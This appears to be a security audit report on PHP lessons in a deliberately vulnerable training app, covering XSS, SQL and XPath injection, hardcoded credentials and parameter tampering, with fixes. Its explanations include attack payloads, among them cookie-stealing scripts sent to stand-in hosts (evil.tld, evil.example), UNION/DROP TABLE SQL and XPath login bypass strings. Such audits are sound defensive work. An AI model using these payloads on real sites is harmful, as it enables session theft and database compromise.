
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped `$_POST['user']` and `$_POST['resource']` in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$resource = $_POST['resource'];
...
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: The POST parameters `user` (interpolated directly as `$_POST[user]`) and `resource` are embedded into an HTML string and appended to `$this->htmlContent` (line 87), which is rendered as page markup (the string itself contains `<h4>`/`<span>` tags). No `htmlspecialchars()` or output encoding is applied. An attacker can craft a page that auto-submits a POST request (e.g., via a hidden auto-submitting form) with `user` = `<img src=x onerror=alert(document.cookie)>` or a payload in `resource`; the payload is reflected into the rendered page and executes in the victim's browser in the application's origin, allowing session/cookie theft, privileged actions on behalf of the victim, or phishing content injection.

## challenges/single/BusinessLayerAccessControl/index.php



## challenges/single/FailOpenAuthentication/index.php



## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Missing authorization on administrative config page (forced browsing / direct request)
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-425
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The code dispatches to `showConfig()` purely based on the request path ending in `/conf`, with no authentication or authorization check of any kind (no session/role validation, no capability check). Any unauthenticated attacker who guesses or enumerates the URL gains direct access to a configuration page that is presented as an administrative function ("You can reset the admin password"), bypassing the intended access control — the classic forced-browsing/direct-request flaw this lesson is built around. In this training challenge the page only renders a message, limiting immediate impact, but the same pattern protecting a real password-reset endpoint would let an unauthenticated user reach admin functionality (and would then be HIGH/CRITICAL). The fix is to enforce an authentication/authorization check server-side before serving the config route rather than relying on the URL being "unguessable".

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Hardcoded credentials in source code
- **File**: `challenges/single/ForgotPassword/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```php
    const USERNAME = "admin";
    const FAV_COLOR = "green";
    const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The username and password for the "admin" account are hardcoded as plaintext constants in the source. Anyone with access to the repository or the deployed source (source code disclosure, directory listing, public repo) learns the credential `admin` / `!sj@LHU88&2G` without interacting with the recovery mechanism at all, completely bypassing the authentication/recovery flow. Secrets must be stored outside the codebase (e.g., hashed in a datastore) and never committed to source.

### [MEDIUM] No rate limiting or lockout on password-recovery answer allows brute force
- **File**: `challenges/single/ForgotPassword/index.php:71`
- **CWE**: CWE-307
- **Evidence**:
```php
        if (isset($_POST['submit'])) {

            if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
```
- **Explanation**: The recovery flow validates a low-entropy secret (a favorite color) with no attempt counter, lockout policy, CAPTCHA, or delay. An attacker can script unlimited POST requests to the form and brute-force the `color` parameter over a very small keyspace (common color names), recovering the account password for a known/guessed username. The code's own hints acknowledge the missing lockout ("There is no lock out policy in place, brute force your way!"). Additionally, the mechanism reveals the existing password instead of performing a secure reset, so a successful guess yields a reusable credential. Enforce server-side rate limiting/account lockout and replace password disclosure with a one-time reset token.

## challenges/single/HTTPOnly/index.php

### [LOW] Session cookie set without HttpOnly (and Secure) flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u`, whose value mimics a session token (`SESSION-123456678`), is set with the `httponly` parameter explicitly `false`, and the `secure` flag is also left unset (6th parameter `null` → `false`). Any XSS anywhere on the site can read this cookie via `document.cookie` and exfiltrate it, and the cookie will also be transmitted over plaintext HTTP where it can be sniffed. HttpOnly is only enabled (line 76) when the user explicitly POSTs `httpOnly=true`; the default state leaves the session-style cookie readable by client-side script. In this particular lesson the value is a hardcoded dummy that is never used for authentication, so the direct impact is limited to disclosure of the token itself — but it is exactly the cookie-protection weakness (session cookie exposed to JavaScript) that this code demonstrates.

_No other vulnerabilities found._

## challenges/single/HiddenFields/index.php

### [HIGH] Price tampering via client-controlled hidden field (parameter tampering)
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-472
- **Evidence**:
```php
if (isset($_POST['submit'])) {

    $amountCharged = $_POST['quantity'] * $_POST['price'];
    $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

    if ($_POST['price'] < 3000) {
        $this->setCompleted(true);
    }
}
```
- **Explanation**: The server trusts the `price` value submitted by the browser (transmitted in a hidden form field) to compute the amount charged to the user's credit card. Hidden fields are fully client-controlled: an attacker can intercept the POST request with a proxy (e.g., Burp/ZAP) or craft their own request and set `price` to any value, such as `1`, `0`, or a negative number. The server then calculates the total from the attacker-supplied price and charges that amount, allowing arbitrary manipulation of transaction amounts (financial loss / integrity violation) and bypassing the intended price check (`< 3000`). Prices and other security-relevant data must be derived from server-side state (e.g., a product ID looked up server-side), never from client-supplied fields.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input in lesson output
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The attacker-controlled `$_POST['username']` value is concatenated directly into the page's HTML content without any HTML-escaping (no `htmlspecialchars`/`htmlentities`). The only transformation applied is replacing `\n` with `<br>`, which does not neutralize HTML metacharacters — and even that replacement only happens inside the `if` block, so payloads without a newline are echoed completely raw. An attacker can submit `username=<img src=x onerror=alert(document.cookie)>` (or `<script>...</script>`) to the lesson endpoint; the markup is rendered in the victim's browser, executing arbitrary JavaScript in the context of the application's session. This enables session hijacking/cookie theft, credential capture via injected fake forms, and actions performed on behalf of the logged-in user (e.g., a crafted auto-submitting POST form delivered to a victim). The CRLF acceptance (`urldecode` + `\n` handling) is the intended log-spoofing lesson mechanic, but the sink here is the HTML response, making the exploitable weakness the reflected XSS.

## challenges/single/NumericSQLInjection/index.php

### [CRITICAL] SQL Injection via concatenated user input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `$id` is passed directly from `$_POST['station']` at line 106 (`$this->getWeatherInfo($_POST['station'])`) and is concatenated into the SQL string without any parameterization, type casting, or escaping. Since the value is not quoted in the query, an attacker can inject arbitrary SQL: e.g., `station=101 OR 1=1` returns all rows (the lesson's "success" condition proves injection works), while `station=0 UNION SELECT ...` or `station=1; DROP TABLE ...` (depending on the `\jf::SQL` driver) allows full data exfiltration from other tables, modification/destruction of database contents, or, where DB users permit, file reads (`LOAD_FILE`) and out-of-band exfiltration. The application even reflects the raw query back to the user (line 89), making exploitation trivial. The fix is to use a prepared statement with a bound parameter (e.g., `\jf::SQL("SELECT * FROM ".self::TABLE_NAME." WHERE station = ?", array($id))`).

### [MEDIUM] Reflected XSS via unescaped `$_POST` output
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is interpolated into the HTML response without `htmlspecialchars()`/output encoding. An attacker can craft a POST request (e.g., a form auto-submitted from an attacker-controlled page) with `station=<img src=x onerror=alert(document.cookie)>` or `<script>...</script>`; the payload executes in the browser of any user who is induced to submit it, enabling session/cookie theft, keylogging, or defacement in the context of the application's origin. The same flaw applies to the query-result rows echoed at lines 109–116, which can carry attacker-controlled data via the UNION-based SQL injection above (second-order XSS). All user- and database-derived output should be HTML-encoded before being placed into the page.

## challenges/single/PathBasedAccessControl/index.php



## challenges/single/SessionFixation/index.php



## challenges/single/WeakAuthenticationCookie/index.php



## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in authentication query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: `$_POST['username']` and `$_POST['pass']` are concatenated directly into the XPath expression with no sanitization or parameterization. An attacker can submit a payload such as `username = ' or ''='` and `pass = ' or ''='` (or `' or 1=1 or '`) to break out of the string literal and alter the predicate logic, making the query match all `/employees/employee` nodes. This yields a complete authentication bypass (`count($employees) > 1` marks the lesson completed) and full disclosure of every record in the XML data store — login IDs, account numbers, and salaries — which are then rendered back in the HTML table (lines 81–88). Because XPath has no query-parameterization mechanism in this API, the input must be validated/escaped (e.g., rejecting quotes and XPath metacharacters) before being embedded in the expression.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unescaped `pin` parameter echoed into HTML
- **File**: `challenges/single/XSS1/index.php:68-72`
- **CWE**: CWE-79
- **Evidence**:
```
            $pin = $_POST['pin'];

            if (!is_numeric($pin) || (strlen($pin) != 3)) {
                $message = "Sorry, the pin '$pin' is Invalid";
                $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-controlled `$_POST['pin']` value is interpolated directly into the HTML response without any output encoding (`htmlspecialchars`/`htmlentities`) or context-aware sanitization. Any non-numeric input takes the error branch, where the raw value is reflected back inside a `<div>`. An attacker can craft a POST request (or a page/form that auto-submits it) with `pin=<script>document.location='https://evil.tld/?c='+document.cookie</script>` and `submit=1`; the injected script executes in the victim's browser session on the application's origin, enabling session cookie theft (the lesson hints even reference disclosing the JSESSIONID cookie), credential/credit-card form exfiltration, and arbitrary actions on behalf of the victim.

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS via unescaped user-supplied message rendered into HTML
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
...
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: Raw attacker-controlled input from `$_POST['message']` (line 65) is persisted into the `lesson_XSS2_messages` table by `addMessage()` with no validation or sanitization, and is later interpolated directly into the HTML response at line 78 with no output encoding (no `htmlspecialchars()`/`htmlentities()`). An attacker submits a payload such as `<script>fetch('https://evil.example/?c='+document.cookie)</script>` as a message; because the payload is stored server-side, it executes in the browser session of every user who subsequently views the lesson page (stored/persistent XSS), enabling session-cookie theft, arbitrary actions on behalf of victims, and malware delivery. The payload persists in the database until messages are deleted, so the impact is durable rather than a one-off reflected attack. (Note: the SQL insert itself uses a parameterized placeholder, so no SQL injection is present — the flaw is purely the missing output encoding.)

## challenges/single/XSS3/index.php


